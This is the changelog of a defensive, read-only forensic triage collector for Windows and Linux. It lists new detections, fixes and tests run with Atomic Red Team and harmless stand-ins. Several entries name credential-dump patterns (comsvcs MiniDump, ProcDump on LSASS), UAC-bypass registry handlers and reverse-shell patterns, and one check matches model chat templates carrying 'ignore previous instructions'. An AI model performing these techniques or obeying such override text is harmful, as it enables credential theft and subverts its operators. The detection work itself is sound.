- **Every Defender detection was High (Windows).** On a test workstation the ten findings were all detections Defender had already quarantined, ahead of the ones it had not dealt with. A detection is now Review when Defender quarantined, removed, cleaned or blocked it, and High when it reported that it could not act (events 1118 and 1119, now read too) or reported no action; the ten raised are the ones not stopped first, then the newest. The type prefixes in the path (`file:_`, `webfile:_`, `CmdLine:_`) are removed, and a file listed again with its archive or download URL is one finding, not two (97 instead of 120 on that machine). The CSV gains an `ActionFailed` column.
- **A package upgrade made a running process look like a deleted-binary implant (Linux).** After `unattended-upgrades` replaced `/usr/sbin/agetty`, both running `agetty` processes were High "Running process from a DELETED binary": the kernel marks the old copy deleted until the process restarts. When a file is back at the same path, a package owns it and the package manager says it matches the package (`dpkg --verify`, `rpm -V`), the finding is now Review and says an upgrade is waiting for a restart. A binary that is gone, or whose replacement differs from its package, stays High. Found on the first run on a real Ubuntu 26.04 cloud server; `tests/test-linux-detections.sh` covers both cases.

### Documentation
- `docs/PLAYBOOKS.md` (English and Mongolian) gains a recipe for an incident on a container or pod: run the collector on the node, record `docker inspect`, `docker diff`, the logs and the pod before it restarts, hash it, then contain. The collector lists containers but does not judge each one; this covers the gap by hand.

## [1.17.0] — 2026-12-06

### Added
- **Six persistence and credential settings the Atomic Red Team round showed were not read (Windows).** A Winlogon `Shell` or `Userinit` value in the user's own hive, which Windows uses instead of the machine one (High, T1547.004; HKLM was the only place read). An LSA security package that is not a Windows one, from `Lsa` or `Lsa\OSConfig`: High when its DLL is missing or not validly signed, Review when it is signed, since some security products add one (T1547.005; the list was reported but never judged, and `OSConfig` was not read). WDigest `UseLogonCredential = 1`, which keeps logon passwords in LSASS and is usually set just before a dump (High, T1112 and T1003.001). An `ms-settings`, `mscfile`, `exefile` or `Launcher.SystemSettings` handler under HKCU, the fodhelper and eventvwr UAC bypass (High, T1548.002). Every `RunOnceEx` entry, at most ten (Review, T1547.001). A script (`.vbs`, `.js`, `.bat`, `.cmd`, `.ps1`, `.hta` and similar) in either Startup folder, where programs put a shortcut (Review, T1547.001; it was listed only). All are reads a standard user can make; HKCU is the collecting user's hive, as for the Run keys.
- **Three event readings, after a comparison with Chainsaw's built-in hunts (Windows).** A service installed (event 7045) whose image path runs a shell or script host (`cmd /c`, `%COMSPEC%`, PowerShell, mshta, rundll32, regsvr32, wscript, cscript), starts from a user-writable folder, or carries a credential dump or encoded URL, at most ten (High, T1543.003); on a developer workstation none of 65 installed services matched. What Microsoft Defender itself detected (events 1116 and 1117): one finding per threat and path, at most ten, with the first and last time and the action Defender reported, and every detection in `EventLogs\evt_defender_detections.csv` (High; no technique, it is the antivirus's verdict). With Administrator, a member added to a privileged group (events 4728, 4732, 4756; Administrators, Backup Operators, Remote Desktop Users, Domain, Enterprise and Schema Admins and similar), a local member named from the local account list rather than a lookup (Review, T1098). The first two need no Administrator. Nothing is copied from Chainsaw, whose code and rules are GPL-3.0; only the choice of what to look at.
- **Event 104 (Windows).** Clearing any log other than Security writes event 104 to the System log; it is now High like 1102 and names the logs cleared. Atomic Red Team T1685.005-2 clears System and Application and was found only through the Security log before.
- **sudo credential caching (Linux).** A `timestamp_timeout` below 0 or `!tty_tickets` in sudoers keeps a sudo password cached for good or across the user's terminals (Review, T1548.003, next to the `NOPASSWD` check).

### Fixed
- **`evt_7045.csv` was empty on every host (Windows).** Event 7045 (service installed) was read from the Security log; it is written to the System log. Found while comparing with Chainsaw.

### Tests
- The Sandbox lab gains W41 to W49, one stand-in for each new check (the LSA package one in `Lsa`, because `Lsa\OSConfig` is writable only by TrustedInstaller); all nine raise their finding. `tests/test-linux-detections.sh` gains the sudo caching case and its control run.

## [1.16.1] — 2026-12-06

### Added
- **SilentProcessExit monitors (Windows).** `persistence` read the IFEO `Debugger` value but not the other way IFEO starts a program: a `MonitorProcess` under `SilentProcessExit\<program>`, which WER runs every time that program exits or is killed (T1546.012). One that is armed (the program's `GlobalFlag` has 0x200 and `ReportingMode` has bit 1) is High; one that is configured but not armed is Review; both are listed in the report. Found in the Atomic Red Team round: T1546.012-2 and -3 set such monitors on `notepad.exe` and `whoami.exe` and nothing was reported. `tests/Test-IfeoNumber.ps1` covers how the two values are read (DWORD, decimal or hex string).

### Fixed
- **Two technique IDs that ATT&CK has revoked (Windows).** Enterprise ATT&CK v20.1 moved "Disable or Modify Tools" from T1562.001 to T1685 and "Clear Windows Event Logs" from T1070.001 to T1685.005, under a new Defense Impairment tactic, and renamed Defense Evasion to Stealth. The Defender, blocklist and log-clearing findings carried the old IDs, which now only redirect; they carry the current ones. Found while matching the techniques to Atomic Red Team, whose index already uses the new IDs; checked against the ATT&CK STIX data (only these two of the 60 emitted IDs are revoked).
- **One hung helper program stopped the whole collection (Windows).** The collector waited without a limit for `whoami`, `net`, `ipconfig`, `netstat`, `quser`, `netsh`, `route`, `arp`, `hostname` and `vssadmin`. Atomic Red Team test T1546.012-3 sets a SilentProcessExit monitor on `whoami.exe` through Image File Execution Options, and the run after it never got past `sysinfo`. Each of these helpers now runs with a time limit (30 s, 60 s for the slow ones); one that does not finish is left behind and the collection moves on; its place in the report says so, and a note names the helper and the likely cause. It is not killed: with a SilentProcessExit monitor in place, terminating the helper makes the caller wait for the same monitor, which the Sandbox lab showed; killing it would also break the rule that the collector does not control processes on the host. A helper left behind keeps a copy of the run's standard handles, so a caller that captures the output through a pipe can wait until it ends; the note says so, and writing the output to a file or the console avoids it. `tests/Test-Bounded.ps1` covers the rule with `ping.exe` standing in for a hung helper, so no registry value is written.
- **A cron job or systemd unit that only wrote to `/tmp` was reported as starting a program there (Linux).** The rule matched a temp path anywhere on the line, so `... >> /tmp/backup.log`, `rm -f /tmp/app.pid` or `ExecStartPre=/bin/mkdir -p /tmp/x`, all common in real jobs and units, raised "runs a program from a temporary directory". It now reports only a program kept in `/tmp`, `/dev/shm` or `/var/tmp`, or a script there handed to a shell or interpreter (`sh /tmp/x.sh`, `python3 /var/tmp/a.py`), and the cron finding names the file the line came from. Found in the Atomic Red Team round, where a test cron line that wrote to `/tmp/atomic.log` and a test unit that touched marker files in `/tmp` were both reported.
- **A red Set-Acl error on the console when the output folder is on a mapped or shared folder (Windows).** Making the evidence folder private is best effort and was meant to fail quietly, but the error was not a terminating one, so the empty handler never saw it and PowerShell printed it. Seen in Windows Sandbox, where a mapped host folder cannot resolve the sandbox account. The folder is still created and the run is unchanged.
- **A stray carriage return in `Tatar.ps1`.** One blank line ended in two carriage returns, so Git stored the file with mixed line endings and the released copy differed by one byte from a checkout. No behaviour changed.

### Documentation
- **Atomic Red Team round** in `docs/VALIDATION.md`: 60 Windows tests in Windows Sandbox and 30 Linux tests in a container, each classed as a finding, reported only, missed (a check is missing, or nothing was left to find) or not run, with the fifteen missing Windows checks named. It found the hung-helper and `/tmp` bugs and the missing SilentProcessExit check above.
- **Mongolian review of every operator page.** Twelve wording fixes (a misspelt verb, an invented noun for "persistence", "ангилалаар" for "ангиллаар", and others), the informal "чи" replaced by "та" where four pages addressed the reader informally, and the new 1.15 and 1.16 paragraphs rewritten where they read as translated. No mixed Latin and Cyrillic letters, untranslated English sentences or missing suffix hyphens were found.
- `docs/PLAYBOOKS.md` (English and Mongolian) gains the `drivers` and `kernelmods` playbooks, which had recommendations in the collectors but no page.
- `check_readme_parity.py --pairs` now also holds IOC-FEEDS, PLAYBOOKS, WALKTHROUGH, REPORTING and SECURITY-MODEL to an exact mirror; all five already were.
- `docs/DESIGN-artifact-engine.md` records that the engine was decided against, and why.
- **README: how it works, and your first triage.** A diagram under the introduction shows the three steps (collect, judge, explain) with what each produces, in English and Mongolian, with SVG sources in `docs/`; a new section shows what a run gives back, an excerpt of `summary.txt` from the Sandbox lab, and where to go next. The tagline no longer calls the tool a collector, and the badges are down to five.
- **New banner and a social preview image.** The banner says what the tool now does ("Collect. Judge. Explain.") and shows findings through the lens instead of calling it a collector; it stays readable at the width the README shows it. `docs/social-preview.png` (1280×640) is for the repository's social preview, set by hand in the GitHub settings. Both have an SVG source in `docs/` so they can be edited instead of redrawn.
- `docs/COVERAGE.md` understated three Windows rows: Run keys, Startup folders and scheduled tasks are judged when they start a program from a risky folder (since 1.11), and UserAssist, MUICache and RunMRU raise findings, not only reports. A reader comparing tools from that page saw "Report" where the collector judges.

## [1.16.0] — 2026-12-03

### Added
- **Kernel drivers (Windows).** `drivers` used to list the running drivers and judge nothing. It now reads two registry values a standard user can read: test signing or disabled integrity checks in the boot options (`SystemStartOptions`) is High, T1553.006; the Microsoft vulnerable driver blocklist explicitly turned off (`CI\Config\VulnerableDriverBlocklistEnable = 0`) is Review, T1562.001. Every running or auto-start driver is then checked: one that loads from a user-writable folder (a profile, a temp folder, the Recycle Bin) is High and one from ProgramData outside Microsoft's folder Review, T1543.003 and T1068; one without a valid Authenticode signature is High when it is running and unsigned or altered, Review otherwise; a running driver whose file is gone is Review, T1014. Class `kernel-driver`, at most 300 drivers and 30 seconds (`stats.KernelDrivers`); an ordinary workstation has about 220 and takes 3 to 4 seconds. No driver is loaded, unloaded or sent a request.
- **Driver hashes for known-vulnerable driver feeds (Windows).** `hashes` adds the running and auto-start drivers to `binary_hashes.txt`, so a feed of known-vulnerable driver hashes (LOLDrivers) finds a bring-your-own-vulnerable-driver offline, as a High IOC finding. `docs/IOC-FEEDS.md` (English and Mongolian) says how to build that feed. The collector downloads nothing.
- **Kernel modules (Linux).** `kernelmods` used to print the taint number. It now decodes `/proc/sys/kernel/tainted` (a force-loaded module is High), names each module `/proc/modules` marks out-of-tree or unsigned (Review; vendor drivers built with DKMS look like this, so the finding names the module for the allowlist), and names a loaded module with no `.ko` under `/lib/modules` for the running kernel (Review), T1547.006 and T1014 (`stats.KernelModules`). Where `/lib/modules` is absent, as in a container, the last check is skipped and a note says so.
- **`relatedIds[]` on every finding (schema 1.9, both editions).** The ids of the other findings a correlation rule linked to this one, sorted, recorded both ways and whether or not the link raised the confidence; empty when nothing was linked. `tatar-siem.py` writes them with the fingerprints they point at, so a link can be followed across scans.
- **Viewer: evidence, links and comparison.** A finding shows its fingerprint, the report file and section it came from, and its `relatedIds` as buttons that show the linked finding. **Compare with an earlier scan** loads a second file of the same host and marks each finding new, changed or unchanged by fingerprint, lists the gone ones and adds a filter; the rule is `tatar-diff.py`'s, run in the page. The page still makes no network request and renders every value as text.

### Changed
- **`linux/README.md` is split into English and Mongolian files** (`linux/README.mn.md`), held to an exact mirror by `check_readme_parity.py --pairs` like the other pairs; the single-file mode stays for any future file with both halves.
- `schemaVersion` is 1.9. The new field is additive; a 1.8 consumer keeps working.

### Tests
- `tests/Test-Driver.ps1` (the location rule, and a live check that no driver in `system32\drivers` is called risky), `tests/test-kernel-modules.sh` (taint letters, `/proc/modules` flags, modules without a file), relatedIds cases in both correlation suites, both contract harnesses assert that every finding carries `relatedIds` naming findings of the same document, `tests/test-siem.py` and `tests/test-viewer.py` cover the new fields and the comparison.

## [1.15.0] — 2026-12-02

### Added
- **URLs to a bare public IP address (both editions).** A URL whose host is a public IPv4 address or a bracketed public IPv6 address (`http`, `https`, `ftp`), in a running command line, the PowerShell or shell history and, with Administrator, the command lines of event 4688. Review, T1105. Only a public address counts, by the same rule as `external_ips.txt`: an internal, loopback or documentation address in a URL is everyday admin work and is not reported. A credential dump and an encoded URL on the same line still win.
- **Unsigned binaries in user folders (Windows).** `.exe .dll .scr .com .msi .sys` files in Downloads, Desktop, Public and the Startup folder (last 30 days, three folder levels deep, without `bin`, `obj`, `node_modules` and other build or package folders) and in temp (last 14 days, from the walk the module already made) have their Authenticode signature read. Unsigned, self-signed, untrusted, unreadable, or not matching the file: Review, T1204.002, class `unsigned-binary`. User folders are checked before temp, so updaters staging thousands of files cannot crowd out a download; at most 150 files and 20 seconds, the first ten by name and the rest in one finding, all in the report (`stats.UnsignedUserBinaries`). Measured on a developer workstation: three seconds added to the module.
- **Machine-learning model files (both editions).** Model files in Downloads, Desktop and the Hugging Face, Ollama and LM Studio caches are read as bytes and matched as text; nothing is unpickled, rendered or loaded. A pickle (`.pkl .pickle .pt .pth .bin .ckpt .joblib`, raw or inside a PyTorch zip) whose GLOBAL or STACK_GLOBAL names a command-running function (`os.system`, `posix.system`, `subprocess.Popen`, `builtins.eval` and similar) is High, T1195 and T1059.006. A chat template (GGUF metadata up to 32 MB in, `tokenizer_config.json`, `chat_template.json`, `.jinja`, an Ollama template blob) that reaches Python internals (`__globals__`, `__subclasses__`, the bug class of CVE-2024-34359) is High; one that carries command or instruction-override text (`powershell`, `Start-Process`, `curl -`, `ignore previous instructions`) is Review; both T1195. Class `ml-model`; read in 1 MB windows through one buffer, at most 200 files and 30 seconds (`stats.MlModelFiles`). A full `-All` run on a workstation went from 70 s and 416 MB peak to 73 s and 432 MB.

### Tests
- `tests/fixtures/text-indicator-cases.tsv` gains 13 bare-IP cases (public, private, loopback, documentation range, IPv6, a host name that starts with digits).
- `tests/fixtures/ml-model-cases.tsv` (31 cases, bytes written as escapes, so no real pickle or model file is stored), run by `tests/Test-MlModel.ps1` and `tests/test-ml-model.sh`.
- `tests/Test-SignatureVerdict.ps1`: the status-to-words rule, and a live check that a system binary has nothing to say.
- `tests/fixtures/artifact-class-cases.tsv`: the two new classes.

### Documentation
- MODULES, MITRE_ATTACK, COVERAGE and AV-SAFETY (English and Mongolian) describe the three checks, what they read and their bounds; the viewer has guidance for `ml-model` and `unsigned-binary`.

## [1.14.1] — 2026-12-02

### Fixed
- **`-e` on a non-PowerShell command line was read as an encoded command (Windows).** The encoded-command pattern matches PowerShell's abbreviations of `-EncodedCommand`, down to `-e`, and it was applied to every process. On a workstation running Docker Desktop, four `wsl.exe -d docker-desktop ... -e ...` processes were reported. The pattern now applies to PowerShell and to command lines that start PowerShell, and the finding names the pattern in words instead of printing the regular expression.
- **The collector reported identical copies of itself (Windows).** A second download of `Tatar.ps1` in Downloads was a Mark-of-the-Web finding, and a copy in a scanned folder an `obfscan` finding, because the script names every pattern it looks for. A file that is byte-identical to the running script (same length, then same SHA-256) is now skipped and counted in the report. Only an identical file qualifies: another script named `Tatar.ps1`, or an older version of the collector, is still reported.

### Tests
- `Test-StaticReviewFixes.ps1`: `Test-SelfCopy` against an identical copy, a same-length different file and another script named `Tatar.ps1`; the encoded-command pattern gated to PowerShell.
- **ShellCheck runs at warning level.** CI ran it for errors only. At warning level it reported four places, all intentional (`/proc` read through `ls | grep` for numeric PIDs, and the artifact index matching its own glob patterns); each now carries a directive with the reason, and any new warning fails the build.

### Documentation
- **`docs/AFTER-COLLECTION.mn.md` and `docs/TOOLS.mn.md`.** Every operator-facing page now has a Mongolian twin, held to an exact mirror by `check_readme_parity.py --pairs`.
- **`docs/VALIDATION.md`: the Windows technique-injection round re-measured on 1.14.0** (it had not been since 1.10.0): of 29 stand-ins, 23 raise a finding, 4 are reported only, 2 cannot be produced in Windows Sandbox; the five stand-ins for the 1.13 and 1.14 detections all raise one. `-Quick` measured at 11 to 15 seconds on a workstation. The detection-pack round no longer implies that Defender ran inside the Sandbox: it does not, and the antivirus evidence comes from the workstation runs.

## [1.14.0] — 2026-11-24

### Added
- **Credential dumps by another program (Windows).** Running command lines, the PowerShell history (`ConsoleHost_history.txt`) and, with Administrator, the command lines of up to 2000 process-creation events (4688) are checked for comsvcs.dll MiniDump (by name or ordinal 24) and ProcDump against LSASS. A hit is High, T1003.001. A dump runs for seconds, so the history and 4688 are where it is usually still visible. Nothing is opened or dumped: the patterns are matched against text the run already collected.
- **URLs written in hex or base64 (both editions).** The encoded start of `http://` and `https://` in a command line, a shell or PowerShell history line, or a script, where an encoded value starts; the same characters inside a longer hex or base64 run (a certificate, a hex dump) are data and do not count. Review, T1027 and T1140.
- **Office documents that carry a macro (Windows).** `motw` reads Office documents (`.doc .docm .docx .xls .xlsm .xlsb .ppt .pptm` and the template and add-in forms, up to 20 MB) in the folders it already checks, as bytes, and reports one that carries a VBA project (`vbaProject.bin` in an OOXML zip, the UTF-16 `_VBA_PROJECT` stream name in an OLE file), with its Mark-of-the-Web zone when present. The file is never opened by Office and never parsed. Review, T1204.002 and T1566.001. `.one .vbe .wsf` join the downloaded-executable list.
- **Dropped script stages (Windows).** `obfscan` also reads `.vbe .jse .wsf`, and looks for `WinHttp.WinHttpRequest`, `MSXML2.XMLHTTP` and `ADODB.Stream`, the way a dropped script downloads and writes its next file.

### Changed
- **AV-02 allows one table of detection patterns.** To recognise a dump by another program the Windows edition has to name comsvcs, ProcDump and LSASS. They live in one table, `$script:CredDumpRules`; `check_av_safety.py` exempts it only while every line is a pattern-and-label literal and it is used in exactly two places (its definition and `Get-TextIndicator`). A call, a variable or a third use inside or around it fails AV-02, which three mutations confirmed. The words still fail the check anywhere else.

### Tests
- `tests/fixtures/text-indicator-cases.tsv` (19 cases), run by `tests/Test-TextIndicator.ps1` (with the credential-dump cases and five synthetic macro-marker cases; no document with a macro is stored in the repository) and `tests/test-text-indicator.sh` on every CI job.

### Documentation
- **`docs/IOC-FEEDS.md` (English and Mongolian): a watchlist of dual-use services.** Telegram's Bot API, Discord's file CDN and paste sites as optional feed entries where the context makes them suspicious, with what a hit means: exact names only (a parent domain does not match its subdomains), the Windows DNS cache as the likely place of a hit, and every feed hit raised as High, so it is a lead to check.

## [1.13.0] — 2026-11-23

### Fixed
- **The Windows collector reported itself (Windows).** PowerShell writes a script block it rates as suspicious to event 4104 even with script-block logging off, and the collector names the tools it looks for, so its own code was in `evt_4104.csv`. An IOC feed naming `psexesvc.exe`, `winpmem.exe`, `autoruns64.exe` or `mimikatz` then matched the collector's source and raised four High findings about the tool, not the host. Measured in Windows Sandbox: with script-block logging off, four false findings before the fix and none after; with it on, none either way, because the collector's blocks fell outside the 50 most recent events. A 4104 whose text is part of the running script is now left out of `evt_4104.csv` and counted in the report; only text identical to the running file qualifies, so naming another script `Tatar.ps1` hides nothing. The 500 most recent 4104 events are read so that 50 remain after the collector's own are removed.

### Added
- **Logging coverage (both editions).** `eventlogs` (Windows) and `logs` (Linux) now end with what the host records at all. Windows: PowerShell script-block, module and transcription logging; whether event 4688 carries the command line; whether the Security log holds any 4688 (measured only when the log can be read, because a filtered query the run may not read answers "no events" too); Sysmon; and the enabled state, maximum size, record count and oldest event of eleven key channels. Linux: auditd, a persistent or in-memory journal, a syslog daemon, an authentication log. Each gap becomes a module limitation, "logging gap on this host: ...", and `stats.LoggingGaps` counts them: an empty event section on a host that records little is not a clean host. Everything is read; nothing is switched on or changed. On a Windows 11 workstation, not elevated, it reported three gaps: script-block logging off, no command line in 4688, and the Task Scheduler log disabled.
- **`external_ips.txt` (both editions).** The public remote addresses of established TCP connections, with the port and the process, for the analyst to look up afterwards on their own machine; `stats.ExternalAddresses` counts the addresses. Loopback, private, link-local, shared, documentation, benchmarking, multicast and reserved ranges are left out; an IPv4-mapped IPv6 address is judged as its IPv4. The collector looks nothing up. Not written on the netstat (Windows) or netstat/lsof (Linux) fallback path, which is stated.

### Tests
- `tests/fixtures/public-address-cases.tsv`, 40 cases, run by `tests/test-public-address.sh` and `tests/Test-PublicAddress.ps1` on every CI job.

## [1.12.4] — 2026-11-23

### Fixed
- **A large IOC feed made a run take minutes (both editions).** Every indicator was searched for separately: on Windows one regular expression per indicator over every evidence file, on Linux a few processes per indicator. A feed of 10,000 hashes added 413 s to a Windows run and 37 s to a Linux run, so a feed of known malware from a public source was not practical. Both editions now read the feed into lookup sets once, cut each text into the runs of characters an indicator can be made of, and look the runs up; each candidate is still confirmed by the same boundary rule (`Get-IocPattern`, `ioc_match`), so what matches is unchanged. Measured on the same hosts: 10,000 hashes now take 3.6 s on Windows and 0.8 s on Linux, and a feed of 1.2 million indicators 35 s and 13.8 s. On Linux an indicator listed twice now raises one finding, as on Windows, and an indicator too long for a command line no longer stops the evidence scan. Details in `docs/VALIDATION.md`.

### Tests
- The IOC boundary case table is also run through the new matcher, alone and among 3,000 decoys, in both editions; it now has 32 cases. The hostile-feed tests add a feed of 60,000 (Windows) and 120,000 (Linux) indicators under the existing time limit, which the per-indicator search could not meet.

### Documentation
- **`docs/IOC-FEEDS.md` (English and Mongolian):** how to recognise known malware offline. What a feed catches and what it cannot, measured feed sizes, how to prepare a feed from public sources with a short standard-library snippet, and why an online lookup is a separate step agreed with the client.

## [1.12.3] — 2026-11-20

### Fixed
- **Windows Home lost the logon events (Windows).** `quser.exe` is not part of Windows Home. The sessions module called it unguarded, so the missing command ended the module early: `net session` and the 4624/4625 queries were skipped, an error was counted and the run exited with code 2. The call is now made only when `quser.exe` exists; otherwise the report says so, the gap is listed under "not collected", and the rest of the module runs. Found on a Windows 11 Home run; a static test covers it.

### Tests
- **RI-10 in the release-integrity gate**: every script in `tools/` may import only the Python standard library, as `docs/TOOLS.md` promises. The gate reads the syntax tree and runs nothing; its proof test now breaks 16 things.

### Documentation
- The four screenshots in `docs/` no longer carry embedded metadata: only the image chunks are kept, so the pixels are unchanged. `docs/TRANSLATION_NEEDED.md` lists the English-only pages added since its last pass. `check_viewer.py` prints its usage instead of a traceback when given a folder or a missing file.
- **`docs/SECURITY-MODEL.md` (English and Mongolian)** is one page that says what the tool promises (each promise linked to the AV claim or test that holds it), what it does not, the three trust boundaries, where the third-party code is (none, except the `winpmem` the operator supplies), and how to check the claims yourself. The README opens with a short "Nothing leaves the machine" note that links to it.
- **Three new guides, each in English and Mongolian**: `docs/WALKTHROUGH.md` (a first investigation in about thirty minutes with two harmless stand-ins: baseline, scan, read, compare), `docs/PLAYBOOKS.md` (a short routine for every finding category, built on the `recommendation` text) and `docs/REPORTING.md` (what to cite from a run, where each kind of finding usually belongs, how to state the limits). No script is added.
- **`docs/USAGE`** answers "Can I run it on a disk image or a memory dump?" (no: it collects from a running host) and **`docs/EVIDENCE`** gains a checklist for storing and handing over the evidence folder (copy first, verify the manifest, note the clock, encrypt, do not leave a copy on the host).
- **`docs/SECURITY-TESTING.md`** maps ISO/IEC 27001:2022 Annex A 5.24, 5.26, 5.28, 5.31 and 8.15 and says a certificate belongs to an organisation's management system, never to a tool.
- **README (both languages)** says the `Bypass` execution policy is set for that PowerShell window only; **`docs/ARCHITECTURE` (both languages)** says the allowlist and IOC feeds are read as data and never run.
- **README and `docs/ARCHITECTURE` (both languages) say the evidence folder is confidential**: it holds sensitive information about the examined host, and where a collection is part of a risk assessment or audit it should be handled like those reports.
- **`docs/SECURITY-TESTING.md` maps the OWASP Top 10:2025 (A01-A10), CIS Controls v8.1 (by number and title) and the applicable law** to what the tool does and does not do. Items that do not apply to a command-line collector (authentication, web access control) are marked as such.

## [1.12.2] — 2026-11-19

### Changed
- **`chain_of_custody.txt` records the time zone and the state of the clock** (both editions): a `Time zone` line (name and UTC offset) and a `Clock` line saying the host clock was used and was not compared with an external time source, because the tool is offline. ISO/IEC 27037 asks the examiner to document any difference between the device clock and a reliable time source; the file now makes it plain that this comparison is left to the examiner. `tests/test-security.sh` (S9) and `tests/Test-Security.ps1` (W7) check both lines.

### Tests and documentation
- **A release and repository integrity gate** (`.github/scripts/check_release_integrity.py`, run in CI) fails the build when the CHANGELOG section for the newest release differs from the collectors' version, has no date or is empty; when `release.yml` copies a file that is not there; when a sample log or a document disagrees with the code (module count, field names); when recorded test results are from another release line; when a workflow has an unpinned action, no token permissions, `pull_request_target` or an interpolated outsider-controlled value; and when local-only material is tracked. `tests/test-release-integrity.py` breaks 15 things one at a time in a copy of the tree and requires the gate to catch each.
- **`ci.yml` declares `permissions: contents: read`.** The first run of the gate found it was missing; the jobs only read the repository.
- **`docs/SECURITY-TESTING.md`** records the test results at the current release line (they were still the 1.8.0 numbers) and gains a section that maps the repository and release controls to ISO/IEC 27001:2022 Annex A, ISO/IEC 27037, NIST SP 800-218, OWASP Top 10 CI/CD and OpenSSF Scorecard, with what is not covered. The mapping is the author's own. It was compared with the OWASP, NIST SP 800-218 and SP 800-86, ASVS 4.0.3, ISO/IEC 27001:2022 and Scorecard sources, which corrected five rows of the older OWASP and NIST tables; ISO/IEC 27037 was then compared with its text (hence the change above); the OWASP Top 10 2021 names and SLSA were not.
## [1.12.1] — 2026-11-19

Two findings now read better for the analyst, and the output examples match the shipped tool.

### Changed
- **The script scan names what a pattern means.** A finding for the encoded-command check used to print the whole regular expression; it now says "encoded command argument (-enc / -EncodedCommand)". The hidden-window check reads "hidden window flag (-w hidden)". The report keeps the raw expression on each line.
- **The "executable files in temp or AppData" finding says where they are.** The detail now starts with how many top-level folders hold them and the five largest with their counts, so 30000 files under one installer or runtime folder can be told apart from a few spread out.

### Tests and documentation
- The containment test in `Test-Security.ps1` now names the service whose start mode changed during a run (a CI runner changed one once while the collector, which only reads, was running), so a failure can be explained from the log.
- `Test-EncodedArg.ps1` checks the pattern labels, that both script-scan findings use them, and that the temp-executable finding names the folders.
- The sample log in `docs/OUTPUT.md` shows 6/33 and 26/33, the `summary.json` field names are written in lower case as the schema has them, and the English README says which pages have no Mongolian twin; these were corrected after 1.12.0 was tagged.
## [1.12.0] — 2026-11-19

A new console and viewer layout, a finding for repeated failed SSH logons, the domain role in the report, finding ids that are unique, and a first-run guide in the help.

### Changed
- **A new console layout in both editions.** The banner is now a compact header, a block shows host, case, privilege and the evidence folder, and each module prints one line with a progress bar, its status and its time. When the run is not privileged the header says so and what to do about it. The run ends with a short result block (modules, time, leads, errors, exit code) and where the report and summary are. The layout is plain ASCII, appended line by line, so redirected output, `-Silent` and remote sessions behave as before.
- **The findings viewer has a dark look** with card-style summary fields, and it states when a run was not privileged. The page is still one sealed file with no network access.
- **`--help` and `-Help` start with a short first-run guide** (run the quick profile, open `summary.txt`, load `summary.json` in the viewer), and the Linux help lists the documented `--iocfile` option, which it had left out.

### Added
- **Linux: repeated failed SSH logons from one address are now a finding.** Ten or more `Failed password` lines from the same source address in the last 200 auth-log lines raise a Review finding (T1110). Until now only `lastb` was counted, which needs root. Found by the technique-injection lab (L13).
- **Windows: the domain role is recorded.** `sysinfo` writes the role to the report and, on a domain controller, adds a limitation saying that Active Directory itself is not examined.

### Tests and documentation
- **IOC over allowlist, by address.** Both IOC test suites now cover a finding that the allowlist suppresses by its path and the feed names by an address: the feed wins, and a feed that lists only other addresses (a near miss included) leaves the suppression alone. `docs/ARCHITECTURE.md` and its Mongolian page say in two sentences why the feed wins and how narrow the override is.

### Fixed
- **Linux: several findings in one run could carry the same id** (for example four findings numbered `TTR-F-005`). The counter lived in a shell variable that a pipeline's subshell does not hand back. The number is now counted from the files the findings are written to, and a test fails when two findings share an id. The fingerprint, which identifies a finding across runs, was not affected.
- **Linux: a process that exited during the scan** no longer prints a `/proc/<pid>/cmdline: No such file` message into the console output.

## [1.11.0] — 2026-11-19

New detections in both editions (found by the technique-injection lab), fixes for IOC and allowlist feeds, analyst tools and documentation, and corrected Mongolian text.

### Fixed
- **Linux: a feed it could not use matched nothing without a word.** An IOC feed saved with a byte-order mark, one that is not valid JSON, not an object, or with no indicator in it now makes the run exit 2 and says so in `tatar.log`; a byte-order mark is accepted. An allowlist that is not valid JSON is reported the same way. (Found by the new hostile-feed tests.)
- **Windows: an empty IOC feed, or one with no indicator,** now exits 2 instead of passing silently.
- **Linux: the `Findings: N` count** in `tatar.log` and on the console now includes findings raised from the IOC feed.

### Added
- **Windows detections:** autostart entries (Run keys, Startup folders, scheduled tasks) that start from `Users\Public`, `Windows\Temp`, a user Temp or Downloads folder or the Recycle Bin; Defender real-time protection off and exclusions on such folders (exclusions need Administrator, and the report says so); RDP enabled without network-level authentication; BITS jobs that run a program on completion; PowerShell profiles with download or decode patterns; group-policy script and firewall logging listings. Unit tests in `tests/Test-AutostartTarget.ps1`.
- **Linux detections:** command lines that look like a reverse shell or pipe-to-shell (read from `/proc`, own process tree excluded); cron entries and systemd units that start from `/tmp`, `/dev/shm` or `/var/tmp`; a non-empty `/etc/ld.so.preload`; `NOPASSWD` in sudoers (a note when not readable without root); suspicious lines in shell startup files; `at` jobs, `known_hosts` counts, firewall configuration files and `lastlog` in the report; the world-writable check now also covers `/usr/local/bin` and `/usr/local/sbin` (not `/usr/local/lib`: it holds whole SDKs on build hosts and the walk took minutes). Tests in `tests/test-linux-detections.sh` (privileged checks run only as root with `TATAR_LAB=disposable`).
- **ATT&CK Navigator layer** (`tools/tatar-navigator.py`): one cell per technique id named by a finding, scored by severity, with the finding count and categories in the comment; `--reviews` aware. Tests in `tests/test-navigator.py`.
- `docs/AFTER-COLLECTION.md`: which collected file feeds which analyst tool.
- `docs/COVERAGE.md`: what Tatar Triage collects against the ForensicArtifacts triage groups, and which gaps are worth closing.
- `docs/COMPARISON.md` and a "How it differs" section in both READMEs.
- **IOC feed tests**: `tests/test-ioc-feed.sh` and `tests/Test-IocFeed.ps1` run the real collector with hostile feeds, and check that an IOC beats the allowlist (Linux: a copy of a harmless binary running from /tmp; Windows: a Run entry starting a copy of `ping.exe` from the user Temp folder, removed afterwards). CI runs both.
- IOC feed documentation: a README quick-start paragraph, where matching happens (`docs/MODULES.md`) and how the `fingerprint` is made (`docs/OUTPUT.md`), English and Mongolian.
- `docs/VALIDATION.md`: an IOC feed round with harmless stand-ins, and its findings (not fixed yet).
- `docs/VALIDATION.md`: a technique-injection round (29 Windows and 14 Linux benign stand-ins) with what the collector reported, what it only listed and what it missed.

## [1.10.0] — 2026-11-18

Ideas taken from commercial triage platforms, kept inside the toolkit's rules: offline, read-only, standard user, nothing sent anywhere.

### Added
- **Reviewed verdicts** (`tools/tatar-review.py`). An analyst can record `good`, `suspicious` or `bad` for a finding in a plain `reviewed.json`, keyed by the finding fingerprint so it carries over to later scans. A review is *stale* when the finding's `contentHash` changed since, so a `good` never hides a finding that got worse. `tatar-diff.py --reviews` and `tatar-aggregate.py --reviews` hide what was cleared and tag the rest.
